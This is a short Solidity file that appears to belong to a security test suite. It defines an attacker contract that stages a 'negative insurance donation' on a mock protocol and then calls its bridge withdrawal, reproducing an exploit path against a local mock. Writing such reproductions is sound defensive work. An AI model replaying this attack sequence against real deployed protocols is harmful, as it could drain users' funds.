// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import "./DangoNegativeInsuranceDonationProtocolMock.sol";

contract DangoNegativeInsuranceDonationAttacker {
    DangoNegativeInsuranceDonationProtocolMock public immutable protocol;

    constructor(address target) {
        protocol = DangoNegativeInsuranceDonationProtocolMock(target);
    }

    function stageExploit() external {
        protocol.stageNegativeInsuranceDonation();
    }

    function completeExploit() external {
        protocol.bridgeWithdraw();
    }
}
